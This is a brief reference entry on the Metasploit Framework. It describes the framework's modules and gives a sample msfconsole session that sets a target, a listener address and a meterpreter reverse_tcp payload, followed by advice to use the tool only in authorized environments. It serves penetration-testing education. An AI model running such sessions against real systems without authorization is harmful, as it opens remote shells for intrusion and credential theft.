# Metasploit

**Description:**  
Metasploit Framework is a modular environment for developing, testing, and executing exploits, payloads, and post-exploitation modules. It includes a large collection of exploit modules, auxiliary modules, scanners, and configurable payloads.

**Purpose:**  
Facilitate penetration testing and vulnerability assessment through reusable modules that automate scanning, exploitation, and post-exploitation tasks. It is also used for developing and testing new exploits in controlled labs.

**Main components:**  
- `msfconsole`: the main interactive console.  
- `exploits`: modules that leverage specific vulnerabilities.  
- `payloads`: code executed on the target after exploitation (reverse shells, meterpreter, etc.).  
- `auxiliary`: modules for non-exploit tasks like scanning or fuzzing.  
- `post`: modules for actions after exploitation (credential harvesting, persistence, pivoting).

**Basic examples:**
```text
# Start the console
msfconsole

# Search for a module
search type:exploit name:apache

# Use a module and set options
use exploit/linux/some_exploit
set RHOSTS 10.10.10.5
set LHOST 10.10.14.1
set PAYLOAD linux/x86/meterpreter/reverse_tcp
run
```

**Precautions and best practices:**  
- Understand what each module and payload does before running it.  
- Use Metasploit only in authorized environments.  
- Keep logs and evidence of tests for reporting and remediation.